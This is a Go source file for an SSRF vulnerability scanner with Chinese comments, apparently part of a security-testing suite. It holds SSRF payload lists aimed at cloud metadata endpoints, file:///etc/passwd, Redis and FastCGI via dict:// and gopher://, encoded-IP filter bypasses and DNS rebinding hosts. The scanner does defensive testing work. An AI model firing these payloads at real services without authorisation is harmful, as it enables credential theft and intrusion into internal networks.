package detector

import (
	"encoding/json"
	"fmt"
	"os"
	"regexp"
	"strings"
	"time"

	"github.com/GoodNewsRing/GoodNewsRingSecurityTests/pkg/config"
	"github.com/GoodNewsRing/GoodNewsRingSecurityTests/pkg/scanner"
	"github.com/GoodNewsRing/GoodNewsRingSecurityTests/pkg/utils"
)

// SSRFScanner SSRF漏洞扫描器
type SSRFScanner struct {
	client         *utils.HTTPClient
	payloads       []SSRFPayload
	detectionTests []SSRFDetectionTest
}

// SSRFPayload SSRF测试Payload
type SSRFPayload struct {
	Value           string   `json:"value"`
	Target          string   `json:"target"` // 尝试访问的目标
	ExpectedPattern string   `json:"expected_pattern"`
	Description     string   `json:"description"`
}

// SSRFDetectionTest SSRF检测测试配置
type SSRFDetectionTest struct {
	ParameterTypes []string
	Keywords       []string
	TestEndpoints  []string
}

// NewSSRFScanner 创建SSRF扫描器
func NewSSRFScanner() *SSRFScanner {
	return &SSRFScanner{
		payloads:       getSSRFDefaultPayloads(),
		detectionTests: getSSRFDetectionTests(),
	}
}

// Name 返回扫描器名称
func (s *SSRFScanner) Name() string {
	return "SSRFScanner"
}

// Description 返回扫描器描述
func (s *SSRFScanner) Description() string {
	return "检测服务器端请求伪造(SSRF)漏洞"
}

// Scan 执行SSRF扫描
func (s *SSRFScanner) Scan(target string, options *scanner.ScanOptions) ([]scanner.Vulnerability, error) {
	var vulnerabilities []scanner.Vulnerability
	s.client = newConfiguredHTTPClient(target, options)

	// 使用API目录获取端点
	catalog := config.GetDefaultAPICatalog()
	catalog.BaseURL = target

	// 获取可能存在SSRF漏洞的端点
	ssrfEndpoints := s.getSSRFEndpoints(catalog, options)

	for _, endpoint := range ssrfEndpoints {
		// 测试每个可能存在SSRF的参数
		for _, param := range endpoint.Parameters {
			if s.isSSRFVulnerableParam(param) {
				vuln := s.testSSRF(endpoint, param)
				if vuln != nil {
					vulnerabilities = append(vulnerabilities, *vuln)
					break // 找到一个漏洞就停止测试该端点
				}
			}
		}
	}

	return vulnerabilities, nil
}

// getSSRFEndpoints 获取可能存在SSRF的端点
func (s *SSRFScanner) getSSRFEndpoints(catalog *config.APICatalog, options *scanner.ScanOptions) []config.Endpoint {
	var endpoints []config.Endpoint

	allEndpoints := applyEndpointSelection(catalog, options)
	for _, endpoint := range allEndpoints {
		// 跳过 WebSocket 端点
		if endpoint.Method == "WS" {
			continue
		}

		// 检查端点是否有URL相关参数
		hasURLParam := false
		for _, param := range endpoint.Parameters {
			if s.isSSRFVulnerableParam(param) {
				hasURLParam = true
				break
			}
		}

		if hasURLParam {
			endpoints = append(endpoints, endpoint)
		}
	}

	return endpoints
}

// isSSRFVulnerableParam 判断参数是否可能存在SSRF漏洞
func (s *SSRFScanner) isSSRFVulnerableParam(param config.Parameter) bool {
	ssrfKeywords := []string{"url", "uri", "link", "path", "redirect", "callback", "webhook",
		"src", "source", "target", "dest", "destination", "file", "document"}

	paramLower := strings.ToLower(param.Name)
	for _, keyword := range ssrfKeywords {
		if strings.Contains(paramLower, keyword) {
			return true
		}
	}

	return false
}

// testSSRF 测试SSRF漏洞
func (s *SSRFScanner) testSSRF(endpoint config.Endpoint, param config.Parameter) *scanner.Vulnerability {
	// 准备测试payloads
	testPayloads := []struct {
		value       string
		description string
		dangerous   bool
	}{
		{"http://127.0.0.1/", "内部IP地址(127.0.0.1)", true},
		{"http://localhost/", "本地主机地址", true},
		{"http://0.0.0.0/", "零地址", true},
		{"http://192.168.1.1/", "私有网络地址", true},
		{"http://10.0.0.1/", "私有网络地址", true},
		{"http://172.16.0.1/", "私有网络地址", true},
		{"http://169.254.169.254/latest/meta-data/", "AWS元数据服务", true},
		{"http://metadata.google.internal/", "GCP元数据服务", true},
		{"http://169.254.169.254/metadata/v1/id", "DigitalOcean元数据", true},
		{"file:///etc/passwd", "本地文件读取", true},
		{"file:///C:/windows/system32/drivers/etc/hosts", "Windows文件读取", true},
		{"dict://127.0.0.1:6379/info", "Redis服务探测", true},
		{"gopher://127.0.0.1:9000/", "FastCGI服务探测", true},
		{"http://[::1]/", "IPv6本地地址", true},
		{"http://0177.0.0.1/", "八进制IP绕过", true},
		{"http://2130706433/", "十进制IP绕过", true},
		{"http://0x7f.0x0.0x0.0x1/", "十六进制IP绕过", true},
	}

	for _, test := range testPayloads {
		vuln := s.testPayload(endpoint, param, test.value, test.description)
		if vuln != nil {
			return vuln
		}
	}

	return nil
}

// testPayload 测试单个payload
func (s *SSRFScanner) testPayload(endpoint config.Endpoint, param config.Parameter, payload, description string) *scanner.Vulnerability {
	path := endpoint.Path

	// 替换路径参数
	for _, p := range endpoint.Parameters {
		if p.Type == "path" {
			defaultValue := "1"
			if p.DataType == "string" {
				defaultValue = "test"
			}
			path = strings.Replace(path, ":"+p.Name, defaultValue, -1)
		}
	}

	// 记录正常请求的时间作为基线
	start := time.Now()

	var resp *utils.HTTPResponse
	var err error

	switch param.Type {
	case "query":
		params := map[string]string{param.Name: payload}
		resp, err = s.client.Get(path, params)
	case "body":
		body := fmt.Sprintf(`{"%s": "%s"}`, param.Name, payload)
		resp, err = s.client.Post(path, []byte(body))
	case "path":
		testPath := strings.Replace(path, ":"+param.Name, payload, -1)
		resp, err = s.client.Get(testPath, nil)
	default:
		return nil
	}

	elapsed := time.Since(start)

	if err != nil {
		return nil
	}

	// 分析响应以检测SSRF漏洞
	body := resp.GetBodyString()

	// 检测指标
	indicators := s.analyzeSSRFResponse(body, resp, elapsed)

	if indicators.found {
		severity := scanner.SeverityHigh
		if strings.Contains(description, "元数据") || strings.Contains(description, "文件读取") {
			severity = scanner.SeverityCritical
		}

		vuln := scanner.NewVulnerability(
			scanner.VulnTypeSSRF,
			"服务器端请求伪造(SSRF)漏洞",
			severity,
		)
		vuln.URL = resp.URL
		vuln.Method = endpoint.Method
		vuln.Parameter = param.Name
		vuln.Payload = payload
		vuln.Evidence = fmt.Sprintf("Payload: %s\n检测指示: %s", payload, indicators.evidence)
		vuln.Description = fmt.Sprintf("在 %s 接口的 %s 参数中发现SSRF漏洞。%s", endpoint.Path, param.Name, description)
		vuln.Remediation = "实施SSRF防护措施: 1) 使用白名单限制允许访问的URL/域名; 2) 禁用不需要的URL协议(file://, dict://, gopher://等); 3) 对解析的IP地址进行验证，拒绝内网地址; 4) 使用网络隔离，限制服务器出站连接"
		vuln.CWE = "CWE-918"
		vuln.CVSS = 8.6
		if severity == scanner.SeverityCritical {
			vuln.CVSS = 9.1
		}
		vuln.Scanner = s.Name()
		vuln.AddTag("ssrf")
		vuln.AddTag("server-side-request-forgery")
		vuln.AddReference("https://owasp.org/www-community/attacks/Server_Side_Request_Forgery")
		vuln.AddReference("https://portswigger.net/web-security/ssrf")

		return vuln
	}

	return nil
}

// SSRFIndicators SSRF检测指标
type SSRFIndicators struct {
	found    bool
	evidence string
}

// analyzeSSRFResponse 分析响应以检测SSRF
func (s *SSRFScanner) analyzeSSRFResponse(body string, resp *utils.HTTPResponse, elapsed time.Duration) SSRFIndicators {
	indicators := SSRFIndicators{found: false, evidence: ""}

	// 检查AWS元数据特征
	if strings.Contains(body, "ami-id") || strings.Contains(body, "instance-id") ||
		strings.Contains(body, "instance-type") || strings.Contains(body, "local-ipv4") {
		indicators.found = true
		indicators.evidence += "响应中包含AWS EC2元数据特征; "
	}

	// 检查GCP元数据特征
	if strings.Contains(body, "project-id") || strings.Contains(body, "numeric-project-id") ||
		strings.Contains(body, "internal-ip") {
		indicators.found = true
		indicators.evidence += "响应中包含GCP元数据特征; "
	}

	// 检查Linux系统文件特征
	if strings.Contains(body, "root:x:0:0:") || strings.Contains(body, "/bin/bash") {
		indicators.found = true
		indicators.evidence += "响应中包含/etc/passwd内容; "
	}

	// 检查Windows文件特征
	if strings.Contains(body, "Windows IP Configuration") || strings.Contains(body, "127.0.0.1") && strings.Contains(body, "localhost") {
		indicators.found = true
		indicators.evidence += "响应中包含Windows系统文件特征; "
	}

	// 检查错误消息中的SSRF指示
	errorPatterns := []string{
		"connection refused",
		"connection timed out",
		"no route to host",
		"network is unreachable",
		"Connection refused",
		"Connection timed out",
	}

	bodyLower := strings.ToLower(body)
	for _, pattern := range errorPatterns {
		if strings.Contains(bodyLower, strings.ToLower(pattern)) {
			indicators.found = true
			indicators.evidence += fmt.Sprintf("响应包含网络连接错误信息(%s); ", pattern)
			break
		}
	}

	// 检查Redis响应特征
	if strings.Contains(body, "redis_version") || strings.Contains(body, "redis_mode") {
		indicators.found = true
		indicators.evidence += "响应中包含Redis服务信息; "
	}

	return indicators
}

// testDNSRebinding 测试DNS重绑定攻击
func (s *SSRFScanner) testDNSRebinding(endpoint config.Endpoint, param config.Parameter) *scanner.Vulnerability {
	// DNS重绑定payload - 使用已知的DNS重绑定服务
	dnsRebindPayloads := []string{
		"http://attacker-controlled-domain.com/",
		"http://make-127.0.0.1-rebind.r7.io/",
	}

	for _, payload := range dnsRebindPayloads {
		vuln := s.testPayload(endpoint, param, payload, "DNS重绑定攻击")
		if vuln != nil {
			vuln.Name = "SSRF: DNS重绑定漏洞"
			vuln.Description += " 该漏洞可能通过DNS重绑定攻击绕过IP地址验证"
			return vuln
		}
	}

	return nil
}

// LoadPayloadsFromFile 从文件加载SSRF payloads
func (s *SSRFScanner) LoadPayloadsFromFile(filepath string) error {
	data, err := os.ReadFile(filepath)
	if err != nil {
		return err
	}

	var payloads []SSRFPayload
	if err := json.Unmarshal(data, &payloads); err != nil {
		return err
	}

	s.payloads = payloads
	return nil
}

// getSSRFDefaultPayloads 获取默认SSRF payloads
func getSSRFDefaultPayloads() []SSRFPayload {
	return []SSRFPayload{
		{Value: "http://127.0.0.1/", Target: "本地回环", Description: "访问本地服务"},
		{Value: "http://localhost/", Target: "本地主机", Description: "访问本地主机"},
		{Value: "http://192.168.1.1/", Target: "内网地址", Description: "访问内网设备"},
		{Value: "http://169.254.169.254/latest/meta-data/", Target: "AWS元数据", Description: "AWS EC2元数据访问"},
		{Value: "file:///etc/passwd", Target: "系统文件", Description: "本地文件读取"},
	}
}

// getSSRFDetectionTests 获取SSRF检测测试配置
func getSSRFDetectionTests() []SSRFDetectionTest {
	return []SSRFDetectionTest{
		{
			ParameterTypes: []string{"query", "body", "path"},
			Keywords:       []string{"url", "uri", "link", "path"},
			TestEndpoints:  []string{"/api/products", "/api/metrics"},
		},
	}
}

// extractURLsFromBody 从响应体中提取URL
func (s *SSRFScanner) extractURLsFromBody(body string) []string {
	urlPattern := regexp.MustCompile(`https?://[^\s<>"{}|^` + "`" + `\\]*`)
	return urlPattern.FindAllString(body, -1)
}
